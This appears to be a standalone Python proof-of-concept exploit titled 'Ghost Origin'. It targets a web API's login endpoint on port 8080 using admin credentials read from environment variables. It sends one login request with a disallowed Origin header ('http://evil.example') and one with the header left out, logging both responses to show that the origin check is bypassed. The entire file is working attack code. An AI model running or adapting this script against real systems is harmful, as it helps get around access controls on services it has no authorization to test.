# === IMPORTS === #

import os
import time
import requests
from pwn import log
from dotenv import load_dotenv

# === VARIABLES === #

SECRETS = load_dotenv()
URL= os.getenv("IP")
ADMIN_MAIL = os.getenv("ADMIN_MAIL")
ADMIN_PASS = os.getenv("ADMIN_PASS")

# === FUNCTIONS === #

def print_banner():
  print("""
\033[90m  ██████╗ ██╗  ██╗ ██████╗ ███████╗████████╗\033[91m ██████╗ ██████╗ ██╗ ██████╗ ██╗███╗   ██╗\033[0m
\033[90m ██╔════╝ ██║  ██║██╔═══██╗██╔════╝╚══██╔══╝\033[91m██╔═══██╗██╔══██╗██║██╔════╝ ██║████╗  ██║\033[0m
\033[90m ██║  ███╗███████║██║   ██║███████╗   ██║   \033[91m██║   ██║██████╔╝██║██║  ███╗██║██╔██╗ ██║\033[0m
\033[90m ██║   ██║██╔══██║██║   ██║╚════██║   ██║   \033[91m██║   ██║██╔══██╗██║██║   ██║██║██║╚██╗██║\033[0m
\033[90m ╚██████╔╝██║  ██║╚██████╔╝███████║   ██║   \033[91m╚██████╔╝██║  ██║██║╚██████╔╝██║██║ ╚████║\033[0m
\033[90m  ╚═════╝ ╚═╝  ╚═╝ ╚═════╝ ╚══════╝   ╚═╝   \033[91m ╚═════╝ ╚═╝  ╚═╝╚═╝ ╚═════╝ ╚═╝╚═╝  ╚═══╝\033[0m

                                \033[95mdesigned by foxploit\033[0m
  """)

def Ghost_Origin():
  ghost = log.progress("Executing PoC")
  time.sleep(1)
  admin_session = requests.Session()
  log.warning("Executing request with not allowed origin: \033[91mhttp://evil.example\033[0m.")
  time.sleep(1)
  r = admin_session.post(f"http://{URL}:8080/api/login", json={"email": f"{ADMIN_MAIL}", "password": f"{ADMIN_PASS}"}, headers={"Origin": "http://evil.example"})
  log.info(f"Response Status: \033[91m{r.status_code}\033[0m")
  log.info(f"Server Response: \033[91m{r.text}\033[0m")
  time.sleep(1)
  log.warning("Executing request \033[92mwithout origin header.\033[0m")
  r2 = admin_session.post(f"http://{URL}:8080/api/login", json={"email": f"{ADMIN_MAIL}", "password": f"{ADMIN_PASS}"})
  time.sleep(1)
  log.info(f"Response Status: \033[92m{r2.status_code}\033[0m")
  log.info(f"Server Response: \033[92m{r2.text}\033[0m")
  ghost.success("PoC executed successfully")
  pass

if __name__ == "__main__":
  print_banner()
  Ghost_Origin()
